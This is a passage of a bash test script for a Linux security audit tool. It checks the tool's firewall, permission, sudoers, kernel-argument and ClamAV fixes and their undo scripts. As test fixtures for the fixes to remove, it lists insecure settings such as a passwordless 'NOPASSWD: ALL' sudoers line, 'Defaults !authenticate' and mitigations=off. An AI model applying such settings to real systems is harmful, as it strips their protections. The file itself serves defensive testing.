mkdir -m 777 "$W/q"; printf '1\n0\n0\n0\n1\n1\n0\n' > "$W/q/answers"; chmod 666 "$W/q/answers"
printf 'fix\nreport\ncheck:check_screen_lock\nundo\n' > "$W/q/menu"; chmod 666 "$W/q/menu"
AUDIT_GUI_DISPLAY=:0 "$TOOL" --gui --wizard --check firewall,screen_lock,secrets < /dev/null > "$W/run4.out" 2>&1
rc=$?
[[ $rc -eq 0 ]] && ok "KDE run exit status 0" || { bad "KDE run exit $rc"; tail -20 "$W/run4.out"; }
tr '\0' ' ' < "$W/kdialog.log" > "$W/kdialog.txt"
expect "$W/kdialog.txt" "STEP 1 OF 4 · YOUR PC</b></small></p><h2>How do you use this PC?" "wizard step 1 shown"
[[ $(grep -o "How do you use this PC?" "$W/kdialog.txt" | wc -l) -eq 2 ]] && ok "Change answers on the review page goes back to step 1" \
    || bad "Change answers did not go back to step 1"
expect "$W/kdialog.txt" "Ready to check this PC" "wizard review page shown"
expect "$W/kdialog.txt" "Change answers…" "review page offers to change the answers"
expect "$W/kdialog.txt" "Last full check</b>&nbsp;&nbsp;</td><td>20" "wizard overview shows the last full check"
expect "$W/kdialog.txt" "STEP 2 OF 4 · OPTIONS</b></small></p><h2>Options" "wizard options step shown"
expect "$W/kdialog.txt" "--menu" "dashboard shown"
expect "$W/kdialog.txt" "Review and fix problems" "dashboard offers fixes"
expect "$W/kdialog.txt" "Choose what to fix" "fix list shown"
expect "$W/kdialog.txt" "Autolock=true, LockOnResume=true off" "low fix not ticked in the fix list"
expect "$W/kdialog.txt" " — detected: Sunshine is set to start" "wizard shows what it detected"
expect "$W/kdialog.txt" "Choose what other devices on your network may reach" "firewall choice list shown"
expect "$W/kdialog.txt" "Keep 3000/tcp open for node" "firewall list offers the running dev server"
expect "$W/kdialog.txt" "MEDIUM</b></font> &nbsp;The firewall lets in far more than this PC needs</h3>" "fix dialog is rich text"
expect "$W/kdialog.txt" "<td><b>Now</b></td><td>zone 'FedoraWorkstation' opens 1025-65535/udp 1025-65535/tcp" "fix dialog shows the current zone"
expect "$W/kdialog.txt" "zone 'FedoraWorkstation' allows: services dhcpv6-client, samba-client, ssh, mdns" "fix dialog shows the zone as ticked"
expect "$W/kdialog.txt" "No longer reachable from other devices:" "fix dialog names what the new zone blocks"
expect "$W/kdialog.txt" "3000/tcp (node)" "... including the running dev server"
expect "$W/kdialog.txt" "--warningyesnocancel" "a fix with side effects uses the warning dialog"
expect "$W/kdialog.txt" "What the check saw:" "check page shows the settings it saw"
expect "$W/run4.out" "After the fixes that were checked again:" "score after verified fixes"
MD4=$(ls -t "$UH"/Documents/bazzite-security-check/*.md | head -n1)
expect "$MD4" "Fixed during this run - checked again: gone" "verified fix marked in the report"
expect "$MD4" "/undo-all.sh" "a run that applied fixes names its undo script"
expect "$W/kdialog.txt" "Firewall  —  fixed in this run" "dashboard row says the zone fix took"
expect "$MD4" "Open (fixed during this run, then undone)" "a fix undone from the dashboard is open again"
expect "$W/calls.log" "firewall-cmd --zone=FedoraWorkstation --add-port=1025-65535/tcp" "dashboard undo ran"
reject "$W/kdialog.txt" "quot;quot" "no double-escaped HTML"
reject "$W/calls.log" "--new-zone" "no zone created: the zone is narrowed in place"
expect "$W/calls.log" "firewall-cmd --zone=FedoraWorkstation --remove-port=1025-65535/tcp" "the wide range goes now"
expect "$W/calls.log" "firewall-cmd --permanent --zone=FedoraWorkstation --remove-port=1025-65535/udp" "and from the saved settings"
expect "$W/calls.log" "firewall-cmd --permanent --zone=FedoraWorkstation --add-service=mdns" "the zone gets the chosen services"
reject "$W/calls.log" "--add-service=dhcpv6-client" "a service the zone has is not added again"
reject "$W/calls.log" "--remove-service=ssh" "ssh kept (SSH server is in use)"
reject "$W/calls.log" "--remove-service=samba-client" "services the zone allowed on purpose are kept"
reject "$W/calls.log" "--remove-port=25565/tcp" "narrow ports the zone allowed are kept"
expect "$W/kdialog.txt" "port:47990/tcp Keep 47990/tcp open (Sunshine's admin page" "Sunshine admin port offered, but unticked"
reject "$W/calls.log" "--add-port=47984/tcp" "a port the zone opens already is not added again"
reject "$W/calls.log" "--add-port=3000/tcp" "dev server port not opened"
expect "$W/calls.log" "firewall-cmd --zone=FedoraWorkstation --remove-port=47990/tcp" "Sunshine admin port closed"
reject "$W/calls.log" "firewall-cmd --reload" "the zone fix does not reload"
reject "$W/calls.log" "--set-default-zone" "the default zone stays"
[[ "$(stat -c %a "$UH/.ssh/id_ed25519")" == 600 ]] && ok "SSH key now 600" || bad "SSH key mode $(stat -c %a "$UH/.ssh/id_ed25519")"
[[ "$(stat -c %a "$UH/projects/app/.env")" == 600 ]] && ok ".env now 600" || bad ".env mode"
reject "$W/calls.log" "kwriteconfig6 --file kscreenlockerrc" "skipped screen-lock fix did not run"
expect "$W/calls.log" "xdg-open" "report opened at the end"
reject "$W/run4.out" "New since last check" "findings of run 1 are not 'new' after a partial run 2"
UNDO4=$(ls -d "$STATE"/undo/* | tail -n1)
expect "$UNDO4/01-undo.done" "_fc --zone=FedoraWorkstation --add-port=1025-65535/tcp || true" "firewall undo puts the range back (and is marked done)"
cp "$W/fw-state0.json" "$W/fw-state.json"
expect "$UNDO4/02-undo.sh" "chmod 644" "permission undo restores the old mode"
expect "$UNDO4/02-undo.sh" "# FINDING: " "undo steps name their finding"

# ---------------------------------------------------------------- 5. every fix's commands
echo "== 5. every fix builds valid shell commands"
(
    # shellcheck source=../bazzite-sec-audit.sh
    source "$TOOL"
    _load_check_table
    detect_desktop_user
    RUN_ID="test"; RUN_LOG="$W/fix5.log"; STATE_DIR="$STATE"; UI_MODE="none"
    F_SEV=(medium); F_TITLE=(t); F_DETAIL=(d); F_MANUAL=(m); F_FIX=(x); F_STATE=(open); CURRENT_FINDING=0
    # Nothing ticked: in an item list a tick means Expected (left as it is),
    # so every item is fixed.
    ui_checklist() { return 0; }
    ui_yesno() { return 1; }
    apply_change() {
        if bash -n <<< "$1" 2>"$W/err" && bash -n <<< "$2" 2>>"$W/err"; then
            echo "OK $CUR"
        else
            echo "BAD $CUR: $(cat "$W/err")"; printf '%s\n---\n%s\n' "$1" "$2"
        fi
        return 1
    }
    run() { CUR="$1"; "$@" || true; }
    run fix_rebase "ostree-image-signed:docker://ghcr.io/ublue-os/bazzite:stable" "ostree-unverified-registry:ghcr.io/ublue-os/bazzite:stable" r
    run fix_enable_unit uupd.timer masked
    run fix_layered_remove htop kitty
    run fix_repo_setting /etc/yum.repos.d/copr.repo "copr:example.org" gpgcheck 1
    run fix_flatpak_update 2 "$U"
    run fix_flatpak_restrict "system|com.visualstudio.code|escape,host" "${U}|org.example.App|host"
    run fix_kargs_delete mitigations=off nopti
    run fix_anticheat_kargs delete:iommu=pt lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1
    run fix_selinux_config
    run fix_selinux_enforce karg 3
    run fix_sysctl fs.protected_symlinks kernel.randomize_va_space
    run fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
    run fix_llmnr
    # The port fix with firewalld unread first: the real helper reads the
    # stand-in's ruleset, but its D-Bus calls get no answer, so the fix must
    # write nothing and say that firewalld could not be read (an "OK
    # refused-..." line, from apply_change, fails the section).
    eval "$(declare -f _fwr_run | sed '1s/^_fwr_run /_fwr_run_real /')"
    F_FIXNOTE=()
    : > "$W/fw-bus-dead"
    CUR=refused-real; fix_close_ports "3000/tcp|node (pid 4000)|3000/tcp /usr/bin/node|6" || true
    rm -f "$W/fw-bus-dead"
    [[ "${F_FIXNOTE[0]:-}" == *"(firewalld could not be read, and the block needs it)"* ]] \
        && echo "REFUSED real state: ${F_FIXNOTE[0]}"
    # Then firewalld is said to run (the ruleset is still the stand-in's,
    # read by the real helper), so the script is written: once with the
    # gate refusing (nothing written, its reason given), then allowing it.
    _fwr_run() { _fwr_run_real "$@" | sed 's/^S\tfirewalld\t[a-z]*\t.*/S\tfirewalld\trunning\t2.5.2\tnftables\tFedoraWorkstation/'; }
    _fwr_gate() { printf 'refused\tthe stand-in gate says no\n'; }
    F_FIXNOTE=()
    CUR=refused-gate; fix_close_ports "3000/tcp|node (pid 4000)|3000/tcp /usr/bin/node|6" || true
    [[ "${F_FIXNOTE[0]:-}" == *"the stand-in gate says no"* ]] && echo "REFUSED gate"
    _fwr_gate() { printf 'ok\t%s\n' "$1"; }
    run fix_close_ports "3000/tcp|node (pid 4000)|3000/tcp /usr/bin/node|6" "8080/tcp|node (pid 4242, unit dev.service)|8080/tcp node|"
    run fix_close_ports "devzone|3000/tcp|node" "dev zone|1-65535/tcp|ignored"
    run fix_close_ports "FedoraWorkstation|8080/tcp|node (pid 4242, unit dev.service)|reject"
    ( _fwr_run() { _fwr_run_real "$@" | sed 's/^S\tfirewalld\t[a-z]*\t.*/S\tfirewalld\trunning\t2.5.2\tnftables\tFedoraWorkstation/'; printf 'E\tdevzone\t8000/tcp\tstale\t\n'; }
      _fwr_gate_narrow() { printf 'ok\tnarrow\n'; }
      run fix_close_ports "devzone|8000/tcp|nothing listening now|port" )
    run fix_disable_units sshd.service sshd.socket
    run fix_ssh_dropin "PasswordAuthentication no" "KbdInteractiveAuthentication no"
    run fix_lock_account root
    run fix_sudo_line /etc/sudoers.d/bdatest 1 "bdatest ALL=(ALL) NOPASSWD: ALL"
    run fix_sudo_line /etc/sudoers.d/bdatest 2 "Defaults !authenticate"
    run fix_autologin_off /etc/sddm.conf.d/kde_settings.conf
    run fix_autologin_off /etc/gdm/custom.conf
    run fix_autologin_override
    run fix_home_mode "$U" "$UH" 755
    run fix_screen_lock "$U" "Autolock|bool|true|false" "Timeout|int|10|"
    run fix_chmod_files "${U}|644|$UH/a file with spaces"
    run fix_leave_group "$U" docker
    run fix_docker_default_ip
    run fix_containers_localhost 1 "docker|postgres"
    run fix_user_units_off "$U" app-dev.lizardbyte.app.Sunshine.service
    run fix_sunshine_setting "$U" "$UH/.config/sunshine/sunshine.conf" upnp off app-dev.lizardbyte.app.Sunshine.service
    run fix_strip_suid "4755|/opt/x/helper"
    run fix_remove_world_write "${U}|666|$UH/x" "root|666|/etc/y"
    run fix_clamav_install clamav clamav-freshclam
    run fix_clamav_defs disabled
    run fix_clamav_defs enabled
    run fix_clamav_defs masked
    run fix_clamav_defs missing
    run fix_clamav_defs not-found
    run fix_clamav_defs masked-runtime
    run fix_clamav_defs enabled-runtime
    run fix_clamav_custom_off "https://a.example/x.ndb" "http://b.example/p/key123/y.hdb"
    run fix_clamav_install clamav clamav-freshclam clamd
    run fix_clamd_setup 1 1 1 disabled 0 /var/lib/clamav /run/clamd.scan/clamd.sock
    run fix_clamd_setup 1 0 1 masked-runtime 1 /var/lib/clamav /run/clamd.scan/clamd.sock
    run fix_clamd_setup 0 1 0 enabled 1 /var/lib/clamav
    run fix_clamd_group "$U" virusgroup 0
    run fix_clamui_helper 0.6.2 x86_64
    run fix_clamui_helper 0.6.2 aarch64 clamui-privileged-helper-0.6.1-1.aarch64
    run fix_clamav_extra_on "${_CLAMAV_EXTRA_URLS[@]}"
    run fix_clamav_extra_off /var/lib/clamav "${_CLAMAV_EXTRA_URLS[@]}"
) > "$W/fix5.out" 2>&1
n_ok=$(grep -c '^OK ' "$W/fix5.out" || true)
if grep -q '^BAD ' "$W/fix5.out"; then bad "invalid fix commands:"; grep -A8 '^BAD ' "$W/fix5.out"
else ok "all ${n_ok} fix scripts and their undo steps parse"; fi
[[ "$n_ok" -ge 32 ]] && ok "every fix function was exercised" || { bad "only ${n_ok} fixes ran"; cat "$W/fix5.out" | head -20; }
if grep -q '^OK refused-' "$W/fix5.out"; then bad "the port fix wrote a script it had to refuse"; grep '^OK refused-' "$W/fix5.out"
elif grep -q '^REFUSED real state: ' "$W/fix5.out"; then ok "the port fix refuses with firewalld unread, and says why"
else bad "the port fix did not say firewalld could not be read"; fi
# The gate's refusal is only reached when the stand-in's port is one the
# fix would block (the allowed run below it wrote a script).
if grep -q '^OK fix_close_ports' "$W/fix5.out" && ! grep -q '^REFUSED gate$' "$W/fix5.out"; then
    bad "the port fix did not give the gate's reason when it refused"
fi

# ---------------------------------------------------------------- 5b. the malware scan
echo "== 5b. the malware scan and ClamAV's setup"
(
    # shellcheck source=../bazzite-sec-audit.sh
    source "$TOOL"
    _load_check_table
    RUN_LOG="$W/clam.log"; UI_MODE="none"; CURRENT_CHECK=check_deep_malware
    CR="$W/clam-root"; mkdir -p "$CR/var/lib/clamav" "$CR/etc"; AUDIT_ROOT="$CR"; CLAMAV_EXTRA_SIGS=0
    REGULAR_USERS=("$U"); DESKTOP_USER="$U"; IS_OSTREE=1; RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'
    HAVE=""; FLATPAKS=""; SVC=enabled; SCAN_OUT=$'\n----------- SCAN SUMMARY -----------\nScanned files: 10\nInfected files: 0\n'; SCAN_RC=0
    _have() { [[ " $HAVE " == *" $1 "* ]]; }
    _flatpak_installed() { [[ " $FLATPAKS " == *" $1 "* ]]; }
    _unit_state() { printf '%s' "$SVC"; }
    _home_of() { printf '%s' "$UH"; }
    _as_user() {
        local who="$1"; shift
        case "$1" in
            xdg-user-dir) printf '%s' "$UH" ;;
            clamscan|clamdscan|flatpak) [[ "$1" != flatpak || "${2:-}" == run ]] || return 1
                     printf '%s %s%s\n' "$who" "${_AS_USER_SECS:+timeout ${_AS_USER_SECS} }" "$*" >> "$W/clam-scans"
                     if [[ "$who" == "${U}2" && -n "${SCAN_OUT2:-}" ]]; then printf '%s' "$SCAN_OUT2"; return "$SCAN_RC2"; fi
                     printf '%s' "$SCAN_OUT"; return "$SCAN_RC" ;;
        esac
    }
    _as_desktop_user() { _as_user "$DESKTOP_USER" "$@"; }
    defs() { rm -f "$CR"/var/lib/clamav/*; [[ $# -gt 0 ]] || return 0; echo x > "$CR/var/lib/clamav/main.cvd"; echo x > "$CR/var/lib/clamav/daily.cld"; touch -d "$1 days ago" "$CR/var/lib/clamav/daily.cld"; }
    case_() {
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=(); F_NOEXP=()
        CHECK_SKIPPED=(); CHECK_NOTE=(); CHECK_FAILED=(); : > "$W/clam-scans"
        check_deep_malware > /dev/null 2>&1
    }
    scans() { grep -c . "$W/clam-scans" || true; }
    # clam_sum FILES [ERRORS] [INFECTED] — clamscan's summary as clamscan 1.4.6 prints it.
    # Each call has another time, start and end date (and data, definitions
    # count), as real scans do.
    clam_sum() {
        local n; n=$(( $(cat "$W/clam-n" 2> /dev/null || echo 0) + 1 )); echo "$n" > "$W/clam-n"
        printf '\n----------- SCAN SUMMARY -----------\nKnown viruses: %s\nEngine version: 1.4.6\nScanned directories: 9\nScanned files: %s\nInfected files: %s\n%bData scanned: %s.00 MB\nData read: %s.00 MB (ratio 1.00:1)\nTime: %s.000 sec (0 m %s s)\nStart Date: 2026:12:%02d 10:%02d:00\nEnd Date:   2026:12:%02d 10:%02d:%02d\n' \
            "$(( 8708930 + n ))" "$1" "${3:-0}" "${2:+Total errors: $2\n}" "$n" "$n" "$(( n % 60 ))" "$(( n % 60 ))" \
            "$(( n % 28 + 1 ))" "$(( n % 60 ))" "$(( n % 28 + 1 ))" "$(( n % 60 ))" "$(( n % 60 ))"
    }

    # ClamUI without the system's ClamAV: ClamUI cannot scan; the fix layers the packages (clamd too) in one go.
    HAVE=""; FLATPAKS="io.github.linx_systems.ClamUI"; defs; case_
    [[ "${F_SEV[0]:-}" == medium && "${F_TITLE[0]}" == "ClamUI is installed, but ClamAV is not set up on the system" \
       && "${F_FIX[0]}" == "fix_clamav_install clamav clamav-freshclam clamd" && "${F_WARN[0]}" == "downloads|"*$'\n'"needs a reboot|"* \
       && "${F_MANUAL[0]##*$'\n'}" == "# "* && -z "$(bash -n <<< "${F_MANUAL[0]}" 2>&1)" ]] \
       && [[ ${#F_SEV[@]} -eq 1 && "${CHECK_SKIPPED[check_deep_malware]:-}" == "ClamAV is not installed" && "$(scans)" -eq 0 ]] && echo "clamui-without-clamav-offers-the-setup"
    # ... and not again while the layered packages wait for the restart (the image is staged) ...
    RPMOSTREE_JSON='{"deployments":[{"staged":true,"booted":false,"requested-packages":["clamav","clamav-freshclam","clamd"]},{"booted":true}]}'; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_SKIPPED[check_deep_malware]:-}" == *"waits for a restart"* \
       && "${CHECK_NOTE[check_deep_malware]:-}" == *"waiting for the restart: clamav clamav-freshclam"* ]] && echo "clamav-waiting-for-restart-is-not-offered-again"
    # ... but an older image to roll back to, which still lists them, is not a restart that waits.
    RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]},{"booted":false,"requested-packages":["clamav","clamav-freshclam"]}]}'; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_install clamav clamav-freshclam clamd" && "${CHECK_SKIPPED[check_deep_malware]:-}" == "ClamAV is not installed" ]] && echo "rollback-image-is-not-a-pending-restart"
    # Only what the waiting image lacks is offered.
    RPMOSTREE_JSON='{"deployments":[{"staged":true,"requested-packages":["clamav"]},{"booted":true}]}'; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_install clamav-freshclam clamd" && "${CHECK_NOTE[check_deep_malware]:-}" == *"restart: clamav"$'\n'* \
       && "${CHECK_SKIPPED[check_deep_malware]:-}" == *"waits for a restart"* ]] && echo "only-the-missing-package-is-offered"
    RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'
    # Nothing at all, no ClamUI: an optional note with the same fix; ClamTk alone needs nothing.
    FLATPAKS=""; case_
    [[ "${F_SEV[0]:-}" == info && "${F_FIX[0]}" == "fix_clamav_install clamav clamav-freshclam" ]] && echo "no-clamav-is-an-optional-fix"
    FLATPAKS="com.gitlab.davem.ClamTk"; SCAN_OUT="$(clam_sum 10)"; SCAN_RC=0; case_
    [[ ${#F_SEV[@]} -eq 0 && "$(scans)" -eq 1 ]] && grep -q "flatpak run --command=clamscan com.gitlab.davem.ClamTk" "$W/clam-scans" && echo "clamtk-alone-scans-without-setup"
    # ClamTk and ClamUI: ClamTk still scans, and ClamUI's missing ClamAV is still a finding.
    FLATPAKS="com.gitlab.davem.ClamTk io.github.linx_systems.ClamUI"; case_
    [[ "${F_TITLE[0]:-}" == "ClamUI is installed"* && "$(scans)" -eq 1 ]] && echo "clamtk-scans-while-clamui-is-not-set-up"
    # The system's clamscan without freshclam.
    FLATPAKS=""; HAVE="clamscan"; defs 1; case_
    [[ "${F_SEV[0]:-}" == low && "${F_TITLE[0]}" == *"freshclam is not installed" && "${F_FIX[0]}" == "fix_clamav_install clamav-freshclam" && "$(scans)" -eq 1 ]] && echo "clamscan-without-freshclam"
    # ... with freshclam layered and waiting for the restart: a note, no finding, and the scan runs.
    RPMOSTREE_JSON='{"deployments":[{"staged":true,"requested-packages":["clamav","clamav-freshclam"]},{"booted":true,"requested-packages":["clamav"]},{"requested-packages":["clamav"]}]}'; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_NOTE[check_deep_malware]:-}" == *"waiting for the restart: clamav-freshclam"* && "$(scans)" -eq 1 ]] && echo "freshclam-waiting-for-restart"
    # ... and with the only other image a rollback that lists clamav: still offered.
    RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":["clamav"]},{"requested-packages":["clamav","clamav-freshclam"]}]}'; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_install clamav-freshclam" ]] && echo "freshclam-offered-despite-rollback"
    # A malformed status (a string, not a list of packages) hides nothing.
    RPMOSTREE_JSON='{"deployments":[{"staged":true,"requested-packages":"clamav-freshclam-helper"},{"booted":true}]}'; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_install clamav-freshclam" ]] && echo "malformed-status-hides-nothing"
    RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'
    # No definitions: a finding whose fix downloads them, and no scan.
    HAVE="clamscan freshclam"; SVC=disabled; defs; case_
    [[ "${F_SEV[0]:-}" == medium && "${F_TITLE[0]}" == "ClamAV has no virus definitions" && "${F_FIX[0]}" == "fix_clamav_defs disabled" \
       && "${F_AFTER[0]}" == *"updated automatically"* && "${CHECK_SKIPPED[check_deep_malware]:-}" == *"no virus definitions"* && "$(scans)" -eq 0 ]] && echo "no-definitions-offers-download"
    # Only the daily set: incomplete, not "none".
    defs; echo x > "$CR/var/lib/clamav/daily.cld"; case_
    [[ "${F_TITLE[0]:-}" == "ClamAV's virus definitions are incomplete" && "${F_NOW[0]}" == *"incomplete set"* && "$(scans)" -eq 0 ]] && echo "incomplete-definitions"
    # With the service on, the manual steps do not tell to turn it on.
    SVC=enabled; defs; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_defs enabled" && "${F_AFTER[0]}" == "definitions downloaded now" \
       && "$(tr '\n' '|' <<< "${F_MANUAL[0]}")" == "# The service holds the lock freshclam needs: stop it first.|sudo systemctl stop clamav-freshclam.service|sudo freshclam --update-db=main --update-db=daily --update-db=bytecode|sudo systemctl start clamav-freshclam.service|" \
       && "$(bash -n <<< "${F_MANUAL[0]}" 2>&1)" == "" ]] && echo "manual-steps-follow-the-service"
    # Every way the manual steps can come out is shell that can be pasted.
    pasteable=1
    for SVC in enabled disabled masked masked-runtime enabled-runtime not-found; do
        case_; bash -n <<< "${F_MANUAL[0]:-x(}" 2>/dev/null || { pasteable=0; echo "not pasteable for ${SVC}: ${F_MANUAL[0]:-}"; }
    done
    SVC=enabled; [[ $pasteable -eq 1 ]] && echo "manual-steps-can-be-pasted"
    # A runtime mask needs "unmask --runtime"; on only until the restart is turned on for good.
    SVC=masked-runtime; case_
    [[ "${F_MANUAL[0]:-}" == *"sudo systemctl unmask --runtime clamav-freshclam.service"* ]] && echo "runtime-mask-manual-steps"
    SVC=enabled-runtime; case_
    [[ "${F_MANUAL[0]:-}" == *"systemctl enable --now clamav-freshclam.service"* && "${F_AFTER[0]}" == *"updated automatically"* ]] && echo "runtime-enable-made-permanent"
    SVC=disabled
    # Old definitions: a low finding, and the scan still runs.
    defs 12; case_
    [[ "${F_SEV[0]:-}" == low && "${F_TITLE[0]}" == "ClamAV's virus definitions are 12 days old" && "${F_DETAIL[0]}" == *"clamav-freshclam.service is disabled"* && "$(scans)" -eq 1 ]] && echo "old-definitions-found-and-scanned"
    SVC=enabled; defs 0; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_NOTE[check_deep_malware]:-}" == *"updated today (clamav-freshclam.service: enabled)"*"nothing found"* ]] && echo "fresh-definitions-no-finding"
    # The scan runs as the account, stays on each folder's file system, and never as root.
    # It keeps clamscan's summary, which counts the files it could not read.
    grep -q "^${U} timeout 1800 clamscan -r -i --cross-fs=no .* --database=/var/lib/clamav " "$W/clam-scans" && ! grep -q "^root " "$W/clam-scans" \
       && ! grep -q -- "--no-summary" "$W/clam-scans" && echo "scan-as-account-on-one-file-system"
    # A scan stopped by the time limit says so - not that the database is missing.
    SCAN_OUT=""; SCAN_RC=124; case_
    [[ "${CHECK_SKIPPED[check_deep_malware]:-}" == "the scan was stopped after 30 minutes, before it finished"* && "${CHECK_SKIPPED[check_deep_malware]:-}" != *database* && ${#F_SEV[@]} -eq 0 ]] && echo "timeout-is-not-blamed-on-the-database"
    # Definitions that do not load: a finding that downloads them again.
    SCAN_OUT=$'LibClamAV Error: cli_loaddbdir(): No supported database files found in /var/lib/clamav\nERROR: Can\'t open file or directory\n'; SCAN_RC=2; case_
    [[ "${F_TITLE[0]:-}" == "ClamAV cannot load its virus definitions" && "${F_FIX[0]}" == "fix_clamav_defs enabled" && "${CHECK_SKIPPED[check_deep_malware]:-}" == *"cli_loaddbdir"* ]] && echo "broken-definitions-offer-download"
    SCAN_OUT=$'LibClamAV Error: cli_cvdload(): Corrupted CVD header\n'; SCAN_RC=2; case_
    [[ "${F_TITLE[0]:-}" == "ClamAV cannot load its virus definitions" ]] && echo "corrupted-cvd-is-a-database-error"
    SCAN_OUT=$'LibClamAV Error: cli_cvdverify: Can\'t read CVD header\n'; case_
    [[ "${F_TITLE[0]:-}" == "ClamAV cannot load its virus definitions" ]] && echo "unreadable-cvd-is-a-database-error"
    # Without freshclam, nothing offers to download them: the skip says why.
    HAVE="clamscan"; SCAN_OUT=$'LibClamAV Error: cli_cvdload(): Corrupted CVD header\n'; case_
    [[ "${F_TITLE[0]:-}" == *"freshclam is not installed" && ${#F_SEV[@]} -eq 1 && "${CHECK_SKIPPED[check_deep_malware]:-}" == *"freshclam, which downloads them, is not installed"* ]] && echo "broken-definitions-without-freshclam"
    SCAN_OUT="$(clam_sum 10)"; SCAN_RC=0; defs 12; case_
    [[ "${F_TITLE[0]:-}" == *"freshclam is not installed" && ${#F_SEV[@]} -eq 1 && "$(scans)" -eq 1 ]] && echo "old-definitions-without-freshclam"
    defs; case_
    [[ "${F_TITLE[0]:-}" == *"freshclam is not installed" && ${#F_SEV[@]} -eq 1 && "$(scans)" -eq 0 \
       && "${CHECK_SKIPPED[check_deep_malware]:-}" == *"freshclam, which downloads them, is not installed"* ]] && echo "no-definitions-without-freshclam"
    # The check's own error trap stays quiet (a condition that is false is not an error).
    ( set -E; trap 'echo "ERR at $LINENO: $BASH_COMMAND"' ERR; check_deep_malware ) > "$W/clam-err" 2>/dev/null
    ! grep -q "^ERR at" "$W/clam-err" && echo "no-error-trap" || head -3 "$W/clam-err"
    HAVE="clamscan freshclam"; defs 0
    # A file it could not read, even one named "database", is not a database error.
    SCAN_OUT="$UH/Downloads/database.sqlite: Can't open file or directory ERROR"$'\n'"$(clam_sum 10)"; SCAN_RC=2; case_
    [[ ${#F_SEV[@]} -eq 0 && -z "${CHECK_SKIPPED[check_deep_malware]:-}" && "${CHECK_NOTE[check_deep_malware]:-}" == *"could not be read were left out"* ]] && echo "unreadable-file-is-not-a-database-error"
    # Files the account may not read (with -i clamscan lists none of them, exit 2): nothing found, and how many were left out.
    SCAN_OUT="$(clam_sum 120 3)"; SCAN_RC=2; case_
    [[ ${#F_SEV[@]} -eq 0 && -z "${CHECK_SKIPPED[check_deep_malware]:-}" \
       && "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamAV scanned 120 file(s) in: $UH, "*" - nothing found (3 file(s) could not be read or scanned and were left out)" ]] && echo "unreadable-files-are-counted"
    # A clean scan says how many files it scanned and nothing about files left out.
    SCAN_OUT="$(clam_sum 120)"; SCAN_RC=0; case_
    [[ "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamAV scanned 120 file(s) in: "*" - nothing found" ]] && echo "clean-scan-counts-files"
    # Each account's scan adds up.
    REGULAR_USERS=("$U" "${U}2"); SCAN_OUT="$(clam_sum 120 3)"; SCAN_RC=2; case_
    [[ "$(scans)" -eq 2 && "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamAV scanned 240 file(s) in: "*"(6 file(s) could not be read"* ]] && echo "counts-of-every-account-add-up"
    # Only the second account's scan stops: the message names that account; a hit's file name is never a stop.
    SCAN_OUT="$(clam_sum 9)"; SCAN_RC=0; SCAN_OUT2=$'ERROR: scandirs: Memory allocation failed for fname\n'"$(clam_sum 1)"; SCAN_RC2=0; case_
    s1=${CHECK_SKIPPED[check_deep_malware]:-}
    SCAN_OUT=$'/tmp/a\nERROR: fake: Win.Test.EICAR_HDB-1 FOUND\n'"$(clam_sum 9 0 1)"; SCAN_RC=1; SCAN_OUT2=""; case_
    [[ "$s1" == "ClamAV stopped with an error before it scanned the folders of ${U}2 (ERROR: scandirs:"* \
       && "${F_TITLE[0]:-}" == "ClamAV found 2 infected file(s)" && "${CHECK_NOTE[check_deep_malware]:-}" != *"stopped with an error"* ]] && echo "stop-of-one-account-named"
    # An engine error about one file at exit 2 is not definitions that do not load.
    SCAN_OUT=$'LibClamAV Error: cli_scanpe: malformed PE header\n'"$(clam_sum 40 2)"; SCAN_RC=2; case_
    [[ ${#F_SEV[@]} -eq 0 && -z "${CHECK_SKIPPED[check_deep_malware]:-}" && "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamAV scanned 80 file(s)"* ]] && echo "file-engine-error-is-not-broken-definitions"
    # ClamAV's message is quoted from whichever account's scan printed it, first or later
    # (the accounts are scanned in no fixed order, so both arrangements are checked).
    quoted=0
    for e in 1 2; do
        if [[ $e -eq 1 ]]; then SCAN_OUT=$'LibClamAV Error: cli_html_normalise: odd\n'"$(clam_sum 3)"; SCAN_OUT2="$(clam_sum 9)"
        else SCAN_OUT="$(clam_sum 9)"; SCAN_OUT2=$'LibClamAV Error: cli_html_normalise: odd\n'"$(clam_sum 3)"; fi
        SCAN_RC=0; SCAN_RC2=0; case_
        [[ "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamAV scanned 12 file(s) in: "*"(ClamAV said: LibClamAV Error: cli_html_normalise: odd)" ]] && quoted=$((quoted + 1))
    done
    SCAN_OUT2=""
    [[ $quoted -eq 2 ]] && echo "message-of-second-account-quoted"
    REGULAR_USERS=("$U")
    # clamscan that gives up is not "nothing found": a bad option, memory, a temporary folder it cannot write to.
    giveup=1
    # (A bad option ends clamscan before its summary; without a temporary folder libclamav fails every file, exit 0.)
    for SCAN_OUT in $'clamscan: unrecognized option `--bogus\'\nERROR: Unknown option passed\nERROR: Can\'t parse command line options\n'"|2" \
                    $'LibClamAV Error: cli_malloc(): Can\'t allocate memory (65536 bytes).\nERROR: Can\'t allocate memory\n'"$(clam_sum 0)|2" \
                    $'LibClamAV Error: Can\'t create temporary directory for scan: /tmp/20261121_172102-scantemp.d486705759.\n'"$(clam_sum 4)|0"; do
        SCAN_RC=${SCAN_OUT##*|}; SCAN_OUT=${SCAN_OUT%|*}; case_
